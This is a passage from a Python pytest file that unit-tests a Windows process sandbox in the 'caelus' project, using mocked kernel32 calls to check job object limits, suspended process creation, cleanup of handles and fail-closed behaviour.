        return 1

    mock_kernel32.CreateProcessW.side_effect = mock_create_proc
    mock_kernel32.ResumeThread.side_effect = mock_resume
    mock_kernel32.TerminateProcess.side_effect = mock_terminate
    mock_kernel32.WaitForSingleObject.side_effect = mock_wait
    mock_kernel32.CloseHandle.side_effect = mock_close
    monkeypatch.setattr(ctypes, "get_last_error", lambda: 87)

    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    try:
        with pytest.raises(CaelusError, match="Failed to resume thread"):
            process_guard.create_process_suspended("fake.exe")

        assert "ResumeThread_5008" in actions
        assert "TerminateProcess_5007_1" in actions
        assert "WaitForSingleObject_5007_5000" in actions
        assert 5008 in closed_handles
        assert 5007 in closed_handles
    finally:
        process_guard.close()


def test_create_process_suspended_closed_guard_raises(process_guard):
    """WP-M1-03 Task 2 Unit Test 5: Calling create_process_suspended on closed guard raises CaelusError."""
    process_guard.close()
    with pytest.raises(CaelusError, match="closed"):
        process_guard.create_process_suspended("fake.exe")


def test_native_process_handles_deterministic_cleanup(monkeypatch):
    """WP-M1-03 Task 2 Unit Test 6: NativeProcessHandles closes both handles idempotently."""
    from unittest.mock import MagicMock
    import ctypes
    from caelus.security.process_guard import NativeProcessHandles

    closed_handles = []
    mock_kernel32 = MagicMock()
    mock_kernel32.CloseHandle.side_effect = lambda h: closed_handles.append(h) or 1

    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    handles = NativeProcessHandles(h_process=7001, h_thread=7002, pid=1111, tid=2222)
    assert handles.h_process == 7001
    assert handles.h_thread == 7002

    handles.close()
    assert 7002 in closed_handles
    assert 7001 in closed_handles
    assert handles.h_process == 0
    assert handles.h_thread == 0

    # Repeated close is safe
    handles.close()
    assert len(closed_handles) == 2


# =====================================================================
# WP-M1-03 Task 3: Dual Execution Profile Configuration Unit Tests
# =====================================================================

def test_job_profile_enum_values():
    """WP-M1-03 Task 3 Unit Test 1: Verifies JobProfile enum values."""
    from caelus.types import JobProfile
    assert JobProfile.PROFILE_A_TOOL.value == "PROFILE_A_TOOL"
    assert JobProfile.PROFILE_B_BUILD.value == "PROFILE_B_BUILD"
    assert JobProfile("PROFILE_A_TOOL") == JobProfile.PROFILE_A_TOOL
    assert JobProfile("PROFILE_B_BUILD") == JobProfile.PROFILE_B_BUILD


def test_job_profile_validation_rejects_invalid(process_guard):
    """WP-M1-03 Task 3 Unit Test 2: Invalid profile specifications are rejected with ValueError."""
    from caelus.types import JobProfile

    # Valid profile inputs pass
    assert process_guard._validate_profile(JobProfile.PROFILE_A_TOOL) == JobProfile.PROFILE_A_TOOL
    assert process_guard._validate_profile("PROFILE_A_TOOL") == JobProfile.PROFILE_A_TOOL
    assert process_guard._validate_profile(JobProfile.PROFILE_B_BUILD) == JobProfile.PROFILE_B_BUILD
    assert process_guard._validate_profile("PROFILE_B_BUILD") == JobProfile.PROFILE_B_BUILD

    # Invalid profile inputs raise ValueError
    with pytest.raises(ValueError, match="Invalid JobProfile"):
        process_guard._validate_profile("INVALID_PROFILE")

    with pytest.raises(ValueError, match="Invalid JobProfile"):
        process_guard._validate_profile(12345)

    with pytest.raises(ValueError, match="Invalid JobProfile"):
        process_guard._validate_profile(None)

    # Initializing guard with invalid profile raises ValueError
    with pytest.raises(ValueError, match="Invalid JobProfile"):
        WindowsProcessGuard(profile="UNKNOWN_PROFILE")


def test_profile_a_tool_job_object_configuration(monkeypatch, process_guard):
    """WP-M1-03 Task 3 Unit Test 3: Profile A sets 512 MB, active process limit 1, and KILL_ON_JOB_CLOSE."""
    from unittest.mock import MagicMock
    import ctypes
    from caelus.types import JobProfile
    from caelus.security.process_guard import (
        JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE,
        JOB_OBJECT_LIMIT_JOB_MEMORY,
        JOB_OBJECT_LIMIT_ACTIVE_PROCESS,
        PROFILE_A_MEMORY_LIMIT,
        PROFILE_A_ACTIVE_PROCESS_LIMIT,
    )

    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 1001
    mock_kernel32.SetHandleInformation.return_value = 1

    captured_info = []

    def mock_set_info(job, info_class, p_info, info_size):
        obj = getattr(p_info, "_obj", getattr(p_info, "contents", None))
        if obj:
            captured_info.append({
                "limit_flags": obj.BasicLimitInformation.LimitFlags,
                "active_limit": obj.BasicLimitInformation.ActiveProcessLimit,
                "memory_limit": obj.JobMemoryLimit,
            })
        return 1

    mock_kernel32.SetInformationJobObject.side_effect = mock_set_info
    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    job = process_guard._create_job_object(JobProfile.PROFILE_A_TOOL)
    assert job == 1001
    assert len(captured_info) == 1

    cfg = captured_info[0]
    # 1. Kill-on-close must be enabled
    assert bool(cfg["limit_flags"] & JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE)
    # 2. Job commit memory limit must be enabled and set to 512 MB
    assert bool(cfg["limit_flags"] & JOB_OBJECT_LIMIT_JOB_MEMORY)
    assert cfg["memory_limit"] == PROFILE_A_MEMORY_LIMIT
    assert cfg["memory_limit"] == 512 * 1024 * 1024
    # 3. Active process limit must be enabled and set to 1
    assert bool(cfg["limit_flags"] & JOB_OBJECT_LIMIT_ACTIVE_PROCESS)
    assert cfg["active_limit"] == PROFILE_A_ACTIVE_PROCESS_LIMIT
    assert cfg["active_limit"] == 1


def test_profile_b_build_job_object_configuration(monkeypatch, process_guard):
    """WP-M1-03 Task 3 Unit Test 4: Profile B sets 2048 MB, KILL_ON_JOB_CLOSE, and NO active process limit."""
    from unittest.mock import MagicMock
    import ctypes
    from caelus.types import JobProfile
    from caelus.security.process_guard import (
        JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE,
        JOB_OBJECT_LIMIT_JOB_MEMORY,
        JOB_OBJECT_LIMIT_ACTIVE_PROCESS,
        PROFILE_B_MEMORY_LIMIT,
    )

    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 1002
    mock_kernel32.SetHandleInformation.return_value = 1

    captured_info = []

    def mock_set_info(job, info_class, p_info, info_size):
        obj = getattr(p_info, "_obj", getattr(p_info, "contents", None))
        if obj:
            captured_info.append({
                "limit_flags": obj.BasicLimitInformation.LimitFlags,
                "active_limit": obj.BasicLimitInformation.ActiveProcessLimit,
                "memory_limit": obj.JobMemoryLimit,
            })
        return 1

    mock_kernel32.SetInformationJobObject.side_effect = mock_set_info
    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    job = process_guard._create_job_object(JobProfile.PROFILE_B_BUILD)
    assert job == 1002
    assert len(captured_info) == 1

    cfg = captured_info[0]
    # 1. Kill-on-close must be enabled
    assert bool(cfg["limit_flags"] & JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE)
    # 2. Job commit memory limit must be enabled and set to 2048 MB
    assert bool(cfg["limit_flags"] & JOB_OBJECT_LIMIT_JOB_MEMORY)
    assert cfg["memory_limit"] == PROFILE_B_MEMORY_LIMIT
    assert cfg["memory_limit"] == 2048 * 1024 * 1024
    # 3. Active process limit must NOT be set for Profile B (multi-process trees allowed)
    assert not bool(cfg["limit_flags"] & JOB_OBJECT_LIMIT_ACTIVE_PROCESS)
    assert cfg["active_limit"] == 0


def test_profile_configuration_failure_closes_partial_handle_and_raises(monkeypatch, process_guard):
    """WP-M1-03 Task 3 Unit Test 5: Configuration failure cleans up handle and does not fall back."""
    from unittest.mock import MagicMock
    import ctypes
    from caelus.types import JobProfile

    closed_handles = []
    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 8888
    mock_kernel32.SetHandleInformation.return_value = 1
    # Fail SetInformationJobObject
    mock_kernel32.SetInformationJobObject.return_value = 0
    mock_kernel32.CloseHandle.side_effect = lambda h: closed_handles.append(h) or 1
    monkeypatch.setattr(ctypes, "get_last_error", lambda: 87)

    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    # Does NOT fall back to less restrictive profile
    with pytest.raises(CaelusError, match="SetInformationJobObject failed"):
        process_guard._create_job_object(JobProfile.PROFILE_A_TOOL)

    # Must close the partially created handle
    assert 8888 in closed_handles


def test_profile_a_child_assignment_failure_terminates_and_does_not_resume(monkeypatch, process_guard):
    """WP-M1-03 Task 3 Unit Test 6: Profile A rejects second process assignment; terminates child without resuming."""
    from unittest.mock import MagicMock
    import ctypes
    from caelus.types import JobProfile

    actions = []
    closed_handles = []

    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 3001
    mock_kernel32.SetHandleInformation.return_value = 1
    mock_kernel32.SetInformationJobObject.return_value = 1

    def mock_create_proc(app, cmd, p_sa, t_sa, inherit, flags, env, cwd, p_si, p_pi):
        actions.append("CreateProcessW")
        pi_obj = getattr(p_pi, "_obj", getattr(p_pi, "contents", None))
        if pi_obj:
            pi_obj.hProcess = 7701
            pi_obj.hThread = 7702
            pi_obj.dwProcessId = 1234
            pi_obj.dwThreadId = 5678
        return 1

    def mock_assign(job, proc):
        actions.append("AssignProcessToJobObject_FAIL")
        return 0  # Rejection by Job Object

    mock_kernel32.CreateProcessW.side_effect = mock_create_proc
    mock_kernel32.AssignProcessToJobObject.side_effect = mock_assign
    mock_kernel32.TerminateProcess.side_effect = lambda p, code: actions.append(f"TerminateProcess_{p}") or 1
    mock_kernel32.WaitForSingleObject.side_effect = lambda p, ms: actions.append(f"WaitForSingleObject_{p}") or 0
    mock_kernel32.CloseHandle.side_effect = lambda h: closed_handles.append(h) or 1
    monkeypatch.setattr(ctypes, "get_last_error", lambda: 1816)  # ERROR_NOT_ENOUGH_QUOTA

    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    guard = WindowsProcessGuard(profile=JobProfile.PROFILE_A_TOOL)
    try:
        with pytest.raises(CaelusError, match="Failed to assign suspended child process"):
            guard.create_process_suspended("fake.exe")

        assert "CreateProcessW" in actions
        assert "AssignProcessToJobObject_FAIL" in actions
        assert "TerminateProcess_7701" in actions
        assert "WaitForSingleObject_7701" in actions
        assert not mock_kernel32.ResumeThread.called
        assert 7702 in closed_handles
        assert 7701 in closed_handles
    finally:
        guard.close()


def test_profile_b_permits_child_process_creation(monkeypatch, process_guard):
    """WP-M1-03 Task 3 Unit Test 7: Profile B configures multi-process execution successfully."""
    from unittest.mock import MagicMock
    import ctypes
    from caelus.types import JobProfile

    call_order = []
    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 4001
    mock_kernel32.SetHandleInformation.return_value = 1
    mock_kernel32.SetInformationJobObject.return_value = 1
    mock_kernel32.AssignProcessToJobObject.side_effect = lambda j, p: call_order.append("Assign") or 1
    mock_kernel32.ResumeThread.side_effect = lambda t: call_order.append("Resume") or 1
    mock_kernel32.CloseHandle.return_value = 1

    def mock_create_proc(app, cmd, p_sa, t_sa, inherit, flags, env, cwd, p_si, p_pi):
        call_order.append("Create")
        pi_obj = getattr(p_pi, "_obj", getattr(p_pi, "contents", None))
        if pi_obj:
            pi_obj.hProcess = 8801
            pi_obj.hThread = 8802
            pi_obj.dwProcessId = 4321
            pi_obj.dwThreadId = 8765
        return 1

    mock_kernel32.CreateProcessW.side_effect = mock_create_proc
    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(sys, "platform", "win32")

    guard = WindowsProcessGuard(profile=JobProfile.PROFILE_B_BUILD)
    handles = None
    try:
        handles = guard.create_process_suspended("compiler.exe")
        assert guard.profile == JobProfile.PROFILE_B_BUILD
        assert call_order == ["Create", "Assign", "Resume"]
    finally:
        if handles is not None:
            handles.close()
        guard.close()


def test_profile_a_restricted_token_fail_closed(monkeypatch, process_guard):
    """WP-M1-03: Profile A restricted token creation failure fails closed without fallback."""
    from unittest.mock import MagicMock
    import ctypes
    from caelus.types import JobProfile

    mock_kernel32 = MagicMock()
    mock_kernel32.CreateJobObjectW.return_value = 5001
    mock_kernel32.SetHandleInformation.return_value = 1
    mock_kernel32.SetInformationJobObject.return_value = 1
    mock_kernel32.OpenProcessToken.return_value = 0  # Fail token opening!

    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error=True: mock_kernel32)
    monkeypatch.setattr(ctypes, "get_last_error", lambda: 5)
    monkeypatch.setattr(sys, "platform", "win32")

    guard = WindowsProcessGuard(profile=JobProfile.PROFILE_A_TOOL)
    try:
        with pytest.raises(CaelusError, match="OpenProcessToken failed for Profile A restricted token"):
            guard.create_process_suspended("fake.exe")

        # Never fell back to CreateProcessW
        assert not mock_kernel32.CreateProcessW.called
    finally:
        guard.close()







